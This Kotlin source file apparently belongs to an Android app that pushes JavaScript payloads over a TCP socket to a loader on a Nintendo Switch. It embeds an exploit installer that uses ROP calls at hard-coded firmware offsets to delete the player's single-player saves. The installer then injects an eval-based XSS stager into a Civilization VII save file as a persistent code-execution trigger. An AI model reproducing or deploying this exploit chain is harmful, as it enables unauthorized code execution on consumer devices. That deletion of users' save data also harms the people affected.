package com.civswitch.android.core

import android.content.Context
import android.util.Base64
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.io.InputStream
import java.net.InetSocketAddress
import java.net.Socket

object NetworkClient {

    private const val DEFAULT_PORT = 9026
    private const val TIMEOUT_MS = 120_000
    private const val CHUNK_SIZE = 400_000 // chars per loader connection

    private const val STAGER = "<img src=x onerror=\"eval(document.body.textContent" +
            ".match(/XSSP:[0-9]+:[0-9a-f]+/g)" +
            ".map(x=>x.split(':')[2])" +
            ".join('')" +
            ".replace(/../g,x=>String.fromCharCode(parseInt(x,16))))\">"

    private const val INSTALLER_BLOCK = """
(async function() {
try {
const F_CreateFile  = sdk_base + 0xa6700n;
const F_OpenFile    = sdk_base + 0xa78a0n;
const F_CloseFile   = sdk_base + 0xa5a70n;
const F_WriteFile   = sdk_base + 0xa5e00n;
const F_SetFileSize = sdk_base + 0xa6020n;
const F_Commit      = sdk_base + 0xa7de0n;
const F_DeleteFile  = sdk_base + 0xa6710n;
const F_CreateDir   = sdk_base + 0xa6890n;
const F_OpenDir     = sdk_base + 0xa7bb0n;
const F_ReadDir     = sdk_base + 0xa5840n;
const F_CloseDir    = sdk_base + 0xa57b0n;

const STAGER = __STAGER__;
const STAGE_HEX = __STAGE_HEX__;
const TPL_B64_LEN = __TPL_B64_LEN__;

const sfx_h = malloc(8), sfx_sz = malloc(8);
const sfx_wo = malloc(8); write32(sfx_wo, 1n);
const sfx_dh = malloc(8), sfx_dn = malloc(8);
const sfx_pb = malloc(4096);
const sfx_dirbuf = malloc(0x310 * 32);

function sfx_writePath(bytes) {
    for (let i = 0; i < bytes.length; i++) write8(sfx_pb + BigInt(i), BigInt(bytes[i]));
    write8(sfx_pb + BigInt(bytes.length), 0n);
}

function sfx_listDir(dirPath) {
    sfx_writePath(text_encode(dirPath));
    const r = call_rop(F_OpenDir, sfx_dh, sfx_pb);
    if (r !== 0n) return null;
    const entries = [];
    while (true) {
        const rc = call_rop(F_ReadDir, sfx_dn, sfx_dirbuf, read64(sfx_dh), 32n);
        if (rc !== 0n) break;
        const count = Number(read64(sfx_dn));
        if (count === 0) break;
        for (let i = 0; i < count; i++) {
            const base = sfx_dirbuf + BigInt(i * 0x310);
            let name = "";
            for (let j = 0; j < 0x300; j++) {
                const c = Number(read8(base + BigInt(j)));
                if (c === 0) break;
                name += String.fromCharCode(c);
            }
            entries.push({ name, type: Number(read8(base + 0x304n)) });
        }
    }
    call_rop(F_CloseDir, read64(sfx_dh));
    return entries;
}

function sfx_b64dec(s) {
    const A = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    const T = new Uint8Array(256);
    for (let j = 0; j < 64; j++) T[A.charCodeAt(j)] = j;
    const out = [];
    let i = 0, len = s.length;
    while (i < len) {
        const c0 = T[s.charCodeAt(i)], c1 = T[s.charCodeAt(i+1)];
        const p2 = s.charAt(i+2) === '=', p3 = s.charAt(i+3) === '=';
        const c2 = p2 ? 0 : T[s.charCodeAt(i+2)], c3 = p3 ? 0 : T[s.charCodeAt(i+3)];
        const v = (c0 << 18) | (c1 << 12) | (c2 << 6) | c3;
        out.push((v >> 16) & 255);
        if (!p2) out.push((v >> 8) & 255);
        if (!p2 && !p3) out.push(v & 255);
        i += 4;
    }
    return out;
}

const tplB64 = (window.__tpl || []).join("");
if (tplB64.length !== TPL_B64_LEN) {
    await log("E: template upload incomplete - run install again");
    return;
}
window.__tpl = null;

const tpl = sfx_b64dec(tplB64);
if (tpl[0] !== 0x43 || tpl[1] !== 0x49 || tpl[2] !== 0x56 || tpl[3] !== 0x37) {
    await log("E: template bad magic");
    return;
}

const sub = sfx_listDir("save:/saves/Single/");
if (sub) {
    for (let j = 0; j < sub.length; j++) {
        if (sub[j].type !== 1) continue;
        const nm = sub[j].name;
        sfx_writePath(text_encode("save:/saves/Single/" + nm));
        call_rop(F_DeleteFile, sfx_pb);
    }
}

let HPOS = -1;
for (let i = 0; i + 28 < tpl.length; i++) {
    if (tpl[i] !== 0xfe || tpl[i+1] !== 0x5a || tpl[i+2] !== 0x61 || tpl[i+3] !== 0xe8) continue;
    const f = (tpl[i+12] | (tpl[i+13] << 8) | (tpl[i+14] << 16) | (tpl[i+15] << 24)) >>> 0;
    const flag = (tpl[i+16] | (tpl[i+17] << 8) | (tpl[i+18] << 16) | (tpl[i+19] << 24)) >>> 0;
    if ((f & 0xe0000000) === 0x60000000 && flag === 1) { HPOS = i; break; }
}
if (HPOS < 0) { await log("E: currentTurnDate record not found"); return; }
const OLD_LEN = (((tpl[HPOS+12] | (tpl[HPOS+13] << 8) | (tpl[HPOS+14] << 16) | (tpl[HPOS+15] << 24)) >>> 0) & 0x1fffffff) - 1;
let oldVal = "";
for (let k = 0; k < OLD_LEN; k++) oldVal += String.fromCharCode(tpl[HPOS + 20 + k]);
if (oldVal !== "4000 BCE") { await log("E: unexpected record value"); return; }

const NEWVAL = STAGER + "XSSP:0:" + STAGE_HEX;
const VAL_OFF = HPOS + 20;
const TAIL_OFF = VAL_OFF + OLD_LEN + 1;
const newSize = tpl.length + NEWVAL.length - OLD_LEN;
const out = malloc(newSize + 32);
let w = 0;
for (; w + 3 < VAL_OFF - 8; w += 4)
    write32(out + BigInt(w), BigInt(tpl[w] | (tpl[w+1] << 8) | (tpl[w+2] << 16) | (tpl[w+3] << 24)) & 0xffffffffn);
for (; w < VAL_OFF - 8; w++) write8(out + BigInt(w), BigInt(tpl[w]));
write32(out + BigInt(VAL_OFF - 8), BigInt(0x60000000 | (NEWVAL.length + 1)) & 0xffffffffn);
write32(out + BigInt(VAL_OFF - 4), 1n);
for (let k = 0; k < NEWVAL.length; k++) write8(out + BigInt(VAL_OFF + k), BigInt(NEWVAL.charCodeAt(k) & 0xff));
write8(out + BigInt(VAL_OFF + NEWVAL.length), 0n);
for (let k = TAIL_OFF; k < tpl.length; k++) write8(out + BigInt(k + (newSize - tpl.length)), BigInt(tpl[k]));

sfx_writePath(text_encode("save:/saves/Single"));
call_rop(F_CreateDir, sfx_pb);

sfx_writePath(text_encode("save:/saves/Single/XSTRIG.Civ7Save"));
call_rop(F_CreateFile, sfx_pb, BigInt(newSize));
const r2 = call_rop(F_OpenFile, sfx_h, sfx_pb, 6n);
if (r2 !== 0n) { await log("E: open XSTRIG " + toHex(r2)); return; }
call_rop(F_SetFileSize, read64(sfx_h), BigInt(newSize));
const r4 = call_rop(F_WriteFile, read64(sfx_h), 0n, out, BigInt(newSize), sfx_wo);
call_rop(F_CloseFile, read64(sfx_h));
if (r4 !== 0n) { await log("E: write " + toHex(r4)); return; }

sfx_writePath(text_encode("save"));
const cr = call_rop(F_Commit, sfx_pb);
if (cr !== 0n) { await log("E: commit " + toHex(cr)); return; }
await log("INSTALL DONE - reboot, Load Game");

} catch (e) {
await log('EXCEPTION: ' + e.message);
await log(e.stack);
}
})();
"""

    /**
     * Send JS payload to Switch Remote JS Loader and read response stream.
     */
    suspend fun sendPayload(
        host: String,
        port: Int = DEFAULT_PORT,
        jsCode: String,
        onProgress: (String) -> Unit = {}
    ): String = withContext(Dispatchers.IO) {
        val socket = Socket()
        try {
            onProgress("Connecting to $host:$port...")
            socket.connect(InetSocketAddress(host, port), 8000)
            socket.soTimeout = TIMEOUT_MS

            val outStream = socket.getOutputStream()
            outStream.write(jsCode.toByteArray(Charsets.UTF_8))
            outStream.flush()
            socket.shutdownOutput()

            onProgress("Payload sent, waiting for console response...")
            val inStream = socket.getInputStream()
            val buffer = ByteArray(65536)
            val result = StringBuilder()

            var bytesRead: Int
            while (inStream.read(buffer).also { bytesRead = it } != -1) {
                val chunk = String(buffer, 0, bytesRead, Charsets.UTF_8)
                result.append(chunk)
                onProgress(chunk)
            }

            result.toString()
        } catch (e: Exception) {
            val err = "Error communicating with Switch at $host:$port: ${e.localizedMessage}"
            onProgress(err)
            err
        } finally {
            try { socket.close() } catch (_: Exception) {}
        }
    }

    /**
     * Upload the save template and install persistent bootloader trigger.
     */
    suspend fun installPersistence(
        context: Context,
        host: String,
        port: Int = DEFAULT_PORT,
        onProgress: (String) -> Unit
    ): Boolean = withContext(Dispatchers.IO) {
        try {
            onProgress("Reading save_template.bin and stage.hex from assets...")
            val tplBytes = readAssetBytes(context, "save_template.bin")
            if (tplBytes.size < 4096 || !tplBytes.take(4).toByteArray().contentEquals("CIV7".toByteArray())) {
                onProgress("ERROR: Invalid save_template.bin asset")
                return@withContext false
            }

            val stageHex = context.assets.open("stage.hex").bufferedReader().use { it.readText().trim() }
            val tplB64 = Base64.encodeToString(tplBytes, Base64.NO_WRAP)

            // Reset remote state
            onProgress("Resetting remote template buffer on $host:$port...")
            val resetResp = sendPayload(host, port, "log('STARTING INSTALLER');window.__tpl=null;'reset'")
            onProgress("Remote response: $resetResp")

            // Upload chunks
            val totalChunks = (tplB64.length + CHUNK_SIZE - 1) / CHUNK_SIZE
            onProgress("Uploading template in $totalChunks chunk(s)...")

            for (i in 0 until totalChunks) {
                val start = i * CHUNK_SIZE
                val end = minOf((i + 1) * CHUNK_SIZE, tplB64.length)
                val part = tplB64.substring(start, end)

                val chunkJs = "(window.__tpl=window.__tpl||[]).push('$part');'chunk ${i + 1}/$totalChunks'"
                val resp = sendPayload(host, port, chunkJs)
                onProgress("Uploaded chunk ${i + 1}/$totalChunks: $resp")
            }

            // Splice and commit
            onProgress("Injecting persistent savefile trigger into savedata...")
            val applyJs = INSTALLER_BLOCK
                .replace("__STAGER__", JSONObject.quote(STAGER))
                .replace("__STAGE_HEX__", JSONObject.quote(stageHex))
                .replace("__TPL_B64_LEN__", tplB64.length.toString())

            val finalResp = sendPayload(host, port, applyJs, onProgress)
            val success = finalResp.contains("INSTALL DONE")
            if (success) {
                onProgress("SUCCESS! Persistent installer completed successfully.")
            } else {
                onProgress("FAILED: INSTALL DONE was not confirmed by console.")
            }
            success
        } catch (e: Exception) {
            onProgress("EXCEPTION during persistence install: ${e.localizedMessage}")
            false
        }
    }

    private fun readAssetBytes(context: Context, fileName: String): ByteArray {
        val stream: InputStream = context.assets.open(fileName)
        val buffer = ByteArrayOutputStream()
        val data = ByteArray(16384)
        var nRead: Int
        while (stream.read(data, 0, data.size).also { nRead = it } != -1) {
            buffer.write(data, 0, nRead)
        }
        return buffer.toByteArray()
    }
}
